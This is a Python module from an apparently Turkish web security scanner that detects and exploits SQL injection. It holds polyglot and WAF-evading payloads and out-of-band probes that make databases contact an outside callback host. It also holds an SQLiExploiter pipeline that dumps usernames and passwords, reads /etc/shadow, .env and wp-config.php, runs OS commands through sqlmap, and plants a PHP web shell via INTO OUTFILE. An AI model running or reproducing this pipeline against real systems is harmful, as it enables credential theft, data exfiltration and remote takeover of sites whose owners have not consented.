"""websecure.scanners.sqli_probers — websecure.scanners.sqli modülünden ayrıldı (Madde 5: büyük dosya bölme).

Davranış değişmedi; ``websecure.scanners.sqli`` bu adları yeniden dışa aktarır."""
import logging
import time
import re
from typing import Callable, List, Dict, Any, Optional, Tuple
from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse
import requests as _requests

logger = logging.getLogger("websecure.scanners.sqli")


# Polyglot SQLi payload seti: MySQL + MSSQL + Oracle + PostgreSQL + SQLite
# aynı anda etki eden payloadlar — WAF-aware adaptive scan için kullanılır.
_POLYGLOT_SQLI_PAYLOADS: List[str] = [
    # Evrensel hata tetikleyiciler
    "'", "\"", "`;",
    # MySQL error-based
    "' AND extractvalue(1,concat(0x7e,version()))-- -",
    "' AND updatexml(1,concat(0x7e,user()),1)-- -",
    "' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(version(),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",
    # MySQL time-based
    "' AND SLEEP(3)-- -",
    "' OR IF(1=1,SLEEP(3),0)-- -",
    # MSSQL error-based
    "' AND 1=CONVERT(int,@@version)-- -",
    "' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))-- -",
    # MSSQL time-based
    "'; WAITFOR DELAY '0:0:3'-- -",
    # PostgreSQL error-based
    "' AND 1=CAST(version() AS int)-- -",
    # PostgreSQL time-based
    "' AND (SELECT pg_sleep(3))-- -",
    # Oracle
    "' AND 1=TO_NUMBER('x')-- -",
    "' UNION SELECT NULL,NULL FROM DUAL-- -",
    # SQLite
    "' AND 1=1-- -",
    "' UNION SELECT sqlite_version(),NULL-- -",
    # UNION-based (sütun sayısı brute-force)
    "' UNION SELECT NULL-- -",
    "' UNION SELECT NULL,NULL-- -",
    "' UNION SELECT NULL,NULL,NULL-- -",
    "' ORDER BY 1-- -",
    "' ORDER BY 50-- -",
    # Boolean
    "' AND '1'='1-- -",
    "' OR ''='",
    "1 OR 1=1",
    "admin'--",
    # Stacked queries
    "'; SELECT 1-- -",
    "'; SELECT SLEEP(3)-- -",
    "'; WAITFOR DELAY '0:0:3'-- -",
]


class OOBSQLiProber:
    """
    Out-of-band DNS SQLi via OAST callback URL.

    MySQL:      LOAD_FILE(UNC path) -> DNS lookup
    MSSQL:      xp_dirtree / xp_fileexist -> DNS lookup
    Oracle:     UTL_HTTP.REQUEST -> HTTP callback
    PostgreSQL: COPY TO PROGRAM 'nslookup' -> DNS lookup

    Actual confirmation is async — check the OAST server for incoming requests.
    """

    _TEMPLATES: Dict[str, List[str]] = {
        "mysql": [
            "' AND LOAD_FILE(CONCAT('\\\\\\\\','{h}','.wsec\\\\x'))-- -",
            "' UNION SELECT LOAD_FILE(CONCAT(0x5c5c5c5c,'{h}',0x5c5c78))-- -",
        ],
        "mssql": [
            "'; EXEC master..xp_dirtree '//{h}/wsec'-- -",
            "'; EXEC master..xp_fileexist '//{h}/wsec'-- -",
        ],
        "oracle": [
            "' AND UTL_HTTP.REQUEST('http://{h}/wsec')='x'-- -",
            "' UNION SELECT UTL_HTTP.REQUEST('http://{h}/wsec') FROM DUAL-- -",
        ],
        "postgresql": [
            "'; CREATE TEMP TABLE _ws AS SELECT 1; COPY _ws TO PROGRAM 'nslookup {h}'-- -",
        ],
    }

    def probe(
        self,
        url: str,
        param: str,
        session: Any,
        inject_fn: Callable,
        oob_host: str,
    ) -> List[Dict[str, Any]]:
        """
        Send all OOB payloads. Returns list of {db, payload} for each sent request.
        Caller must check OAST server separately for callback confirmation.
        """
        sent: List[Dict[str, Any]] = []
        for db, templates in self._TEMPLATES.items():
            for tpl in templates:
                payload = tpl.format(h=oob_host)
                injected = inject_fn(url, param, payload)
                try:
                    session.get(injected, timeout=10)
                    sent.append({"db": db, "payload": payload})
                except Exception as _fix_e:
                    logger.debug(f"[scanners.sqli] {type(_fix_e).__name__}: {_fix_e!r}")
        return sent


class StackedQueryProber:
    """
    Stacked query (çoklu ifade) SQLi — doz-yanıt zaman kanıtı.

    Kanıt zinciri (hepsi gerekli): hızlı taban (< eşik) → SLEEP(3) ≥ taban+2.5 sn
    → SLEEP(6) ≥ taban+5 sn → kontrol yeniden hızlı. Süre ``resp.elapsed``
    (son denemenin sunucu süresi), duvar saati DEĞİL; engel statüsü (403/429/503)
    ve zaman aşımı kanıt sayılmaz. circlecoffee 2026-12-13: duvar saati + "timeout
    = vuruş" ile Tor gecikmesi, Next.js 404 sayfasında 2 sahte Critical üretti
    (yük isteği tabandan bile hızlıydı).
    """

    _PAYLOADS: List[Tuple[str, str]] = [
        ("'; SELECT SLEEP({d})-- -",        "mysql"),
        ("'; WAITFOR DELAY '0:0:{d}'-- -",  "mssql"),
        ("'; SELECT pg_sleep({d})-- -",     "postgresql"),
        ("||(SELECT SLEEP({d}))||",         "mysql_concat"),
    ]
    _BLOCK_STATUSES = frozenset({403, 429, 503})

    @classmethod
    def _timed(cls, session: Any, url: str, timeout: float) -> Optional[float]:
        """Sunucu yanıt süresi (sn); hata/zaman aşımı/engel → None (kanıt değil)."""
        try:
            r = session.get(url, timeout=timeout)
        except Exception as exc:
            logger.debug(f"[scanners.sqli] stacked timed: {type(exc).__name__}")
            return None
        if getattr(r, "status_code", 0) in cls._BLOCK_STATUSES:
            return None
        try:
            return float(r.elapsed.total_seconds())
        except Exception as _swallowed:
            logger.debug("%s yutuldu: %r", "scanners.sqli._timed", _swallowed)
            return None

    def probe(
        self,
        url: str,
        param: str,
        session: Any,
        inject_fn: Callable,
        time_threshold: float = 2.5,
    ) -> Optional[Tuple[str, str, str]]:
        """Returns (payload, db_hint, evidence) or None."""
        base = self._timed(session, url, 15)
        if base is None or base >= time_threshold:
            return None   # yavaş/engelli taban: zaman farkı ölçülemez
        for tmpl, db_hint in self._PAYLOADS:
            short = self._timed(session, inject_fn(url, param, tmpl.format(d=3)), 15)
            if short is None or short < max(time_threshold, base + 2.5):
                continue
            long_ = self._timed(session, inject_fn(url, param, tmpl.format(d=6)), 20)
            if long_ is None or long_ < max(5.5, base + 5.0):
                continue
            ctrl = self._timed(session, url, 15)
            if ctrl is None or ctrl >= time_threshold:
                continue
            evidence = (
                f"Doz-yanıt doğrulandı: taban {base:.2f}s, SLEEP(3) {short:.2f}s, "
                f"SLEEP(6) {long_:.2f}s, kontrol {ctrl:.2f}s (resp.elapsed) — db_hint: {db_hint}"
            )
            return tmpl.format(d=3), db_hint, evidence
        return None


class SchemaExtractor:
    """
    Non-destructive DB schema extraction via UNION-based SQLi.
    Extracts table names -> column names for sensitive tables.
    Only uses SELECT queries — never modifies data.
    """

    _SENSITIVE_RE = re.compile(
        r"(?i)(user|account|admin|member|customer|password|passwd|secret|"
        r"credential|token|api_key|config|setting|session|auth|login|email)",
    )

    _TABLE_QUERIES: Dict[str, str] = {
        "mysql": (
            "' UNION SELECT GROUP_CONCAT(table_name ORDER BY table_name SEPARATOR '|'),NULL "
            "FROM information_schema.tables WHERE table_schema=database()-- -"
        ),
        "mssql": (
            "' UNION SELECT STRING_AGG(table_name,'|'),NULL "
            "FROM information_schema.tables-- -"
        ),
        "postgresql": (
            "' UNION SELECT STRING_AGG(table_name,'|'),NULL "
            "FROM information_schema.tables WHERE table_schema='public'-- -"
        ),
        "oracle": (
            "' UNION SELECT LISTAGG(table_name,'|') WITHIN GROUP (ORDER BY table_name),NULL "
            "FROM all_tables WHERE ROWNUM<50-- -"
        ),
        "sqlite": (
            "' UNION SELECT GROUP_CONCAT(name,'|'),NULL "
            "FROM sqlite_master WHERE type='table'-- -"
        ),
    }

    _COLUMN_QUERIES: Dict[str, str] = {
        "mysql": (
            "' UNION SELECT GROUP_CONCAT(column_name ORDER BY column_name SEPARATOR '|'),NULL "
            "FROM information_schema.columns WHERE table_name='{t}'-- -"
        ),
        "mssql": (
            "' UNION SELECT STRING_AGG(column_name,'|'),NULL "
            "FROM information_schema.columns WHERE table_name='{t}'-- -"
        ),
        "postgresql": (
            "' UNION SELECT STRING_AGG(column_name,'|'),NULL "
            "FROM information_schema.columns WHERE table_name='{t}'-- -"
        ),
        "sqlite": (
            "' UNION SELECT GROUP_CONCAT(name,'|'),NULL "
            "FROM pragma_table_info('{t}')-- -"
        ),
    }

    # Ayraçla birleşik EN AZ iki ad (GROUP_CONCAT/STRING_AGG çıktısı): "a|b|c".
    _LIST_RX = re.compile(r"(?<![\w|])([a-z_][a-z0-9_]{1,64}(?:\|[a-z_][a-z0-9_]{1,64})+)(?![\w|])", re.I)

    @classmethod
    def _names(cls, text: str) -> List[str]:
        out: List[str] = []
        for run in cls._LIST_RX.findall(text or ""):
            out.extend(run.split("|"))
        return list(dict.fromkeys(out))

    def _union_names(self, url: str, param: str, session: Any, inject_fn: Callable,
                     query: str) -> List[str]:
        """UNION yanıtında olup TABAN yanıtta olmayan adlar. Yalnız yükün
        ürettiği liste kanıttır: sayfanın kendi metni ("Home|About", Next.js
        ``__next_f|``) eskiden tablo adı sanılıyordu (circlecoffee 404 sayfası)."""
        try:
            base = session.get(url, timeout=12)
            r = session.get(inject_fn(url, param, query), timeout=12)
        except Exception as _swallowed:
            logger.debug("%s yutuldu: %r", "scanners.sqli._union_names", _swallowed)
            return []
        if getattr(r, "status_code", 0) in (403, 404, 429, 503):
            return []
        seen = set(self._names(getattr(base, "text", "") or ""))
        return [n for n in self._names(getattr(r, "text", "") or "") if n not in seen]

    def extract_tables(
        self, url: str, param: str, session: Any, inject_fn: Callable, db_hint: str = "mysql"
    ) -> List[str]:
        query = self._TABLE_QUERIES.get(db_hint, self._TABLE_QUERIES["mysql"])
        return self._union_names(url, param, session, inject_fn, query)

    def extract_columns(
        self, url: str, param: str, session: Any, inject_fn: Callable,
        table: str, db_hint: str = "mysql",
    ) -> List[str]:
        tmpl = self._COLUMN_QUERIES.get(db_hint, self._COLUMN_QUERIES["mysql"])
        return self._union_names(url, param, session, inject_fn, tmpl.format(t=table))

    def run_schema_extraction(
        self, url: str, param: str, session: Any, inject_fn: Callable, db_hint: str = "mysql"
    ) -> Dict[str, Any]:
        tables = self.extract_tables(url, param, session, inject_fn, db_hint)
        sensitive = [t for t in tables if self._SENSITIVE_RE.search(t)]
        columns: Dict[str, List[str]] = {}
        for table in sensitive[:5]:  # en fazla 5 hassas tablo
            cols = self.extract_columns(url, param, session, inject_fn, table, db_hint)
            if cols:
                columns[table] = cols
        return {"tables": tables, "sensitive_tables": sensitive, "columns": columns}


class SecondOrderSQLiProber:
    """
    Second-order (persistent) SQLi tespiti.

    Phase 1: Write endpoint'e dormant payload depola.
    Phase 2: Read/process endpoint'te SQL hata imzası ara.
    Farklı kod yolunda tetiklenen injection'ları yakalar.
    """

    _DORMANT: List[str] = [
        "ws_so_{uid}'",
        "ws_so_{uid}\"",
        "ws_so_{uid}' OR '1'='1",
        "ws_so_{uid}' AND 1=1-- -",
        "ws_so_{uid}'; SELECT 1-- -",
    ]

    _ERROR_PATTERNS: List[str] = [
        r"SQL syntax", r"ORA-\d{4}", r"PostgreSQL.*ERROR",
        r"SQLITE_ERROR", r"Unclosed quotation", r"mysql_fetch",
        r"Warning.*mysql", r"syntax error.*unexpected",
    ]

    def probe(
        self,
        write_url: str,
        read_urls: List[str],
        param: str,
        session: Any,
        method: str = "POST",
    ) -> Optional[Dict[str, Any]]:
        import uuid as _uuid
        uid = _uuid.uuid4().hex[:8]

        for tpl in self._DORMANT:
            payload = tpl.format(uid=uid)
            try:
                if method.upper() == "POST":
                    session.post(write_url, data={param: payload}, timeout=10)
                else:
                    session.get(write_url, params={param: payload}, timeout=10)
            except Exception as _swallowed:
                logger.debug("%s yutuldu: %r", "scanners.sqli.probe", _swallowed)
                continue

            for read_url in read_urls:
                try:
                    r = session.get(read_url, timeout=10)
                    for pat in self._ERROR_PATTERNS:
                        if re.search(pat, r.text, re.I):
                            return {
                                "write_url": write_url,
                                "read_url": read_url,
                                "param": param,
                                "payload": payload,
                                "evidence": f"Second-order SQLi: pattern '{pat}' triggered at {read_url}",
                            }
                except Exception as _fix_e:
                    logger.debug(f"[scanners.sqli] {type(_fix_e).__name__}: {_fix_e!r}")
        return None


class StoredSQLiProber:
    """
    Stored SQLi: inject unique string marker at write endpoint,
    check for unescaped reflection at read endpoints.
    Distinct from SecondOrderSQLiProber: focuses on marker reflection, not SQL errors.
    """

    _MARKERS: List[str] = [
        "ws_stored_{uid}'",
        "ws_stored_{uid}\"",
        "ws_stored_{uid}",
    ]

    def probe(
        self,
        write_url: str,
        read_urls: List[str],
        param: str,
        session: Any,
        method: str = "POST",
    ) -> Optional[Dict[str, Any]]:
        import uuid as _uuid
        uid = _uuid.uuid4().hex[:8]
        raw_marker = f"ws_stored_{uid}"

        for tpl in self._MARKERS:
            marker_val = tpl.format(uid=uid)
            try:
                if method.upper() == "POST":
                    session.post(write_url, data={param: marker_val}, timeout=10)
                else:
                    session.get(write_url, params={param: marker_val}, timeout=10)
            except Exception as _swallowed:
                logger.debug("%s yutuldu: %r", "scanners.sqli.probe", _swallowed)
                continue

            for read_url in read_urls:
                try:
                    r = session.get(read_url, timeout=10)
                    if raw_marker in r.text:
                        return {
                            "write_url": write_url,
                            "read_url": read_url,
                            "param": param,
                            "payload": marker_val,
                            "evidence": f"Stored SQLi: marker '{raw_marker}' unescaped at {read_url}",
                        }
                except Exception as _fix_e:
                    logger.debug(f"[scanners.sqli] {type(_fix_e).__name__}: {_fix_e!r}")
        return None


class AdaptivePayloadMutator:
    """
    WAF-aware adaptive payload mutation.
    When a request returns WAF block codes (400/403/406/429),
    automatically generates 8 variant forms and retries.
    """

    _BLOCK_CODES: frozenset = frozenset({400, 403, 406, 429})

    def send_adaptive(
        self,
        url: str,
        session: Any,
        param: str,
        payload: str,
        inject_fn: Callable,
        timeout: int = 10,
    ) -> Optional[Tuple[str, int, str]]:
        """Try payload + variants. Returns (effective_payload, status, body) or None."""
        for variant in self._variants(payload):
            injected = inject_fn(url, param, variant)
            try:
                r = session.get(injected, timeout=timeout)
                if r.status_code not in self._BLOCK_CODES:
                    return variant, r.status_code, r.text
            except Exception as _fix_e:
                logger.debug(f"[scanners.sqli] {type(_fix_e).__name__}: {_fix_e!r}")
        return None

    def _variants(self, payload: str) -> List[str]:
        v = [payload]

        # 1. SQL keyword case swap
        swapped = payload
        for kw in ("SELECT", "UNION", "WHERE", "FROM", "AND", "OR", "SLEEP", "WAITFOR", "ORDER", "BY"):
            swapped = swapped.replace(kw, kw.swapcase())
        v.append(swapped)

        # 2. Inline comment injection between whitespace
        v.append(re.sub(r' ', '/**/', payload))

        # 3. URL encode special chars
        v.append(payload.replace("'", "%27").replace('"', "%22").replace(" ", "%20"))

        # 4. Double URL encode
        v.append(payload.replace("'", "%2527").replace('"', "%2522").replace(" ", "%2520"))

        # 5. Newline-as-space (bypasses space filters)
        v.append(payload.replace(" ", "\n"))

        # 6. Tab-as-space
        v.append(payload.replace(" ", "\t"))

        # 7. MySQL scientific notation for numeric literals
        v.append(re.sub(r'\b(\d+)\b', lambda m: f"{m.group(1)}e0", payload))

        # 8. Hex-encode short string literals inside single quotes
        def _hex_str(s: str) -> str:
            return re.sub(
                r"'([^']{1,20})'",
                lambda m: f"0x{m.group(1).encode().hex()}",
                s,
            )
        v.append(_hex_str(payload))

        return v


class SQLiExploiter:
    """
    Full SQLi exploitation pipeline — runs after confirmed detection.

    Modes (escalating):
    1. dump_schema() — enumerate databases, tables, columns
    2. dump_credentials() — dump user/password tables directly
    3. attempt_os_shell() — escalate to OS command execution via SQLMap
    4. attempt_file_write() — write web shell to filesystem (MySQL INTO OUTFILE)
    5. attempt_file_read() — read sensitive files (/etc/passwd, wp-config.php, .env)

    Uses SQLMap CLI as the execution engine where available.
    Also implements direct UNION-based extraction as fallback.

    SOLID: Single Responsibility — exploitation only (detection is SQLInjectionScanner's job)
    """

    _SENSITIVE_TABLES = re.compile(
        r'(?i)(user|account|admin|member|customer|employee|staff|'
        r'password|credential|auth|login|token|secret|api_key|session|'
        r'oauth|payment|credit|billing|personal|private)'
    )

    _FILE_TARGETS = [
        "/etc/passwd",
        "/etc/shadow",
        "/var/www/html/.env",
        "/var/www/html/wp-config.php",
        "/var/www/html/config/database.php",
        "/var/www/html/config/database.yml",
        "/var/www/html/settings.py",
        "/var/www/html/config.php",
        "C:/Windows/win.ini",
        "C:/inetpub/wwwroot/web.config",
        "C:/xampp/htdocs/.env",
    ]

    def __init__(self, session=None, timeout: int = 120):
        self.session = session or _requests.Session()
        self.timeout = timeout

    @staticmethod
    def _inject_fn(url: str, param: str, payload: str) -> str:
        """Build injection URL by replacing the target parameter value."""
        parsed = urlparse(url)
        params = dict(parse_qsl(parsed.query))
        params[param] = payload
        return urlunparse(parsed._replace(query=urlencode(params)))

    def dump_schema(self, url: str, param: str, db_hint: str = "mysql") -> Dict[str, Any]:
        """
        Extract complete DB schema via UNION-based injection.

        Returns:
            {
                "databases": [...],
                "tables": [...],
                "sensitive_tables": [...],
                "columns": {table: [cols]},
            }
        """
        extractor = SchemaExtractor()
        schema = extractor.run_schema_extraction(url, param, self.session, self._inject_fn, db_hint)

        # Enumerate all databases (MySQL/MariaDB/PostgreSQL)
        databases: List[str] = []
        if db_hint in ("mysql", "mariadb"):
            db_query = (
                "' UNION SELECT GROUP_CONCAT(schema_name ORDER BY schema_name SEPARATOR '|'),NULL "
                "FROM information_schema.schemata-- -"
            )
            try:
                r = self.session.get(self._inject_fn(url, param, db_query), timeout=10)
                databases = re.findall(r'([a-z_][a-z0-9_]{1,64})\|', r.text, re.I)
            except Exception as _fix_e:
                logger.debug(f"[scanners.sqli] {type(_fix_e).__name__}: {_fix_e!r}")

        schema["databases"] = databases or schema.get("tables", [])
        return schema

    def dump_credentials(
        self, url: str, param: str, db_hint: str = "mysql"
    ) -> List[Dict[str, str]]:
        """
        Directly extract username/password from sensitive tables.

        Strategy:
        1. Obtain schema to identify sensitive tables.
        2. For each sensitive table, detect username/password column names via regex.
        3. Extract up to 50 rows per table via UNION SELECT.

        Returns:
            [{"table": "users", "username": "admin", "password": "hash", "url": "..."}]
        """
        results: List[Dict[str, str]] = []
        schema = self.dump_schema(url, param, db_hint)

        for table in schema.get("sensitive_tables", [])[:5]:
            cols = schema.get("columns", {}).get(table, [])
            if not cols:
                continue

            # Identify user/pass columns heuristically
            user_col = next(
                (c for c in cols if re.search(r'(?i)user|login|email|name', c)), None
            )
            pass_col = next(
                (c for c in cols if re.search(r'(?i)pass|hash|secret|token', c)), None
            )

            if not user_col or not pass_col:
                continue

            # Build dump query per DB dialect
            if db_hint in ("mysql", "mariadb"):
                query = (
                    f"' UNION SELECT GROUP_CONCAT({user_col},'§',{pass_col} ORDER BY 1 SEPARATOR '|'),NULL "
                    f"FROM {table} LIMIT 50-- -"
                )
            else:
                query = f"' UNION SELECT {user_col}||'§'||{pass_col},NULL FROM {table} LIMIT 50-- -"

            try:
                r = self.session.get(self._inject_fn(url, param, query), timeout=10)
                rows = re.findall(r'([^|§\n]{1,100})§([^|§\n]{1,100})', r.text)
                for uname, pwd in rows[:50]:
                    results.append({
                        "table": table,
                        "username": uname.strip(),
                        "password": pwd.strip(),
                        "url": url,
                    })
            except Exception as _fix_e:
                logger.debug(f"[scanners.sqli] {type(_fix_e).__name__}: {_fix_e!r}")
                continue

        return results

    def attempt_os_shell(
        self,
        url: str,
        param: str,
        extra_sqlmap_args: Optional[List[str]] = None,
        timeout: int = 180,
    ) -> Dict[str, Any]:
        """
        Escalate SQLi to OS command execution via SQLMap --os-cmd.

        Runs: sqlmap -u URL -p PARAM --os-cmd id --batch --level=3 --risk=2
        Captures first command output (id/whoami).

        Returns:
            {"success": bool, "technique": str, "command_output": str}
        """
        import subprocess
        import shutil
        import tempfile

        sqlmap_bin = shutil.which("sqlmap")
        if not sqlmap_bin:
            return {"success": False, "error": "sqlmap not in PATH"}

        out_dir = tempfile.mkdtemp(prefix="ws_sqlmap_osshell_")

        cmd = [
            sqlmap_bin, "-u", url, "-p", param,
            "--os-cmd", "id",
            "--batch",
            "--level=3",
            "--risk=2",
            "--technique=BEUSTQ",
            f"--output-dir={out_dir}",
            "--disable-coloring",
        ]
        if extra_sqlmap_args:
            cmd.extend(extra_sqlmap_args)

        try:
            proc = subprocess.run(
                cmd, capture_output=True, text=True, encoding="utf-8",
                errors="replace", timeout=timeout, check=False,
            )
            output = proc.stdout + "\n" + proc.stderr
            m = re.search(
                r"command standard output:\s*'([^']+)'|uid=\d+\([^)]+\)",
                output, re.I,
            )
            if m:
                return {
                    "success": True,
                    "technique": "sqlmap_os_cmd",
                    "command": "id",
                    "command_output": m.group(0)[:500],
                    "sqlmap_output": output[:3000],
                }
            return {
                "success": False,
                "error": "No command output found",
                "sqlmap_output": output[:2000],
            }
        except subprocess.TimeoutExpired:
            return {"success": False, "error": f"SQLMap timed out after {timeout}s"}
        except Exception as e:
            logger.debug("%s yutuldu: %r", "scanners.sqli.attempt_os_shell", e)
            return {"success": False, "error": str(e)}
        finally:
            try:
                shutil.rmtree(out_dir)
            except Exception as _fix_e:
                logger.debug(f"[scanners.sqli] {type(_fix_e).__name__}: {_fix_e!r}")

    def attempt_file_read(
        self, url: str, param: str, db_hint: str = "mysql"
    ) -> Dict[str, str]:
        """
        Read sensitive server files via SQLi LOAD_FILE() (MySQL) or pg_read_file (PostgreSQL).

        Returns:
            {file_path: file_content_excerpt, ...}
        """
        results: Dict[str, str] = {}

        for fpath in self._FILE_TARGETS[:8]:
            if db_hint in ("mysql", "mariadb"):
                query = f"' UNION SELECT LOAD_FILE('{fpath}'),NULL-- -"
            elif db_hint == "postgresql":
                query = f"' UNION SELECT pg_read_file('{fpath}',0,10000),NULL-- -"
            else:
                continue

            try:
                r = self.session.get(self._inject_fn(url, param, query), timeout=10)
                content_indicators = (
                    "root:x:", "[extensions]", "DB_PASSWORD",
                    "SECRET_KEY", "define('DB_",
                )
                if any(ind in r.text for ind in content_indicators):
                    # Locate the first indicator and extract surrounding context
                    positions = [r.text.find(ind) for ind in content_indicators if ind in r.text]
                    pos = min(p for p in positions if p >= 0)
                    excerpt = r.text[max(0, pos - 50): min(len(r.text), pos + 1000)]
                    results[fpath] = excerpt.strip()
            except Exception as _fix_e:
                logger.debug(f"[scanners.sqli] {type(_fix_e).__name__}: {_fix_e!r}")
                continue

        return results

    def attempt_file_write(
        self,
        url: str,
        param: str,
        webroot: str = "/var/www/html",
        db_hint: str = "mysql",
    ) -> Optional[str]:
        """
        Write a web shell via MySQL INTO OUTFILE (requires FILE privilege).

        Returns the shell URL if the shell is successfully deployed and responds,
        otherwise None.
        """
        import hashlib

        shell_name = f"ws_{hashlib.md5(str(time.time()).encode()).hexdigest()[:8]}.php"
        shell_path = f"{webroot.rstrip('/')}/{shell_name}"
        shell_content = (
            "<?php if(isset($_GET['c'])){"
            "echo '<pre>'.shell_exec($_GET['c']).'</pre>';} ?>"
        )
        shell_content_escaped = shell_content.replace("'", "\\'")

        if db_hint not in ("mysql", "mariadb"):
            return None

        query = (
            f"' UNION SELECT '{shell_content_escaped}',NULL "
            f"INTO OUTFILE '{shell_path}'-- -"
        )

        try:
            self.session.get(self._inject_fn(url, param, query), timeout=10)
            # Verify shell is reachable
            parsed = urlparse(url)
            shell_url = f"{parsed.scheme}://{parsed.netloc}/{shell_name}"
            r = self.session.get(f"{shell_url}?c=id", timeout=10)
            if "uid=" in r.text or r.status_code == 200:
                return shell_url
        except Exception as _fix_e:
            logger.debug(f"[scanners.sqli] {type(_fix_e).__name__}: {_fix_e!r}")

        return None

    def full_exploitation_pipeline(
        self,
        url: str,
        param: str,
        db_hint: str = "mysql",
        webroot: str = "/var/www/html",
    ) -> Dict[str, Any]:
        """
        Run all exploitation stages in order, escalating on each success.

        Stages:
        1. Schema dump
        2. Credential extraction
        3. Sensitive file reads
        4. OS shell escalation via SQLMap
        5. Web shell drop (only when file access or OS shell succeeded)

        Returns a comprehensive exploitation report dict.
        """
        report: Dict[str, Any] = {
            "url": url,
            "param": param,
            "db_hint": db_hint,
            "schema": {},
            "credentials": [],
            "file_reads": {},
            "os_shell": {},
            "web_shell": None,
        }

        # Stage 1: Schema dump
        try:
            report["schema"] = self.dump_schema(url, param, db_hint)
        except Exception as e:
            logger.debug(f"[SQLiExploiter] schema dump failed: {e!r}")

        # Stage 2: Credential extraction
        try:
            report["credentials"] = self.dump_credentials(url, param, db_hint)
        except Exception as e:
            logger.debug(f"[SQLiExploiter] credential dump failed: {e!r}")

        # Stage 3: File read
        try:
            report["file_reads"] = self.attempt_file_read(url, param, db_hint)
        except Exception as e:
            logger.debug(f"[SQLiExploiter] file read failed: {e!r}")

        # Stage 4: OS shell escalation
        try:
            report["os_shell"] = self.attempt_os_shell(url, param)
        except Exception as e:
            logger.debug(f"[SQLiExploiter] os shell failed: {e!r}")

        # Stage 5: Web shell drop (gated on prior file/OS access evidence)
        if report["os_shell"].get("success") or report["file_reads"]:
            try:
                report["web_shell"] = self.attempt_file_write(url, param, webroot, db_hint)
            except Exception as e:
                logger.debug(f"[SQLiExploiter] web shell failed: {e!r}")

        return report
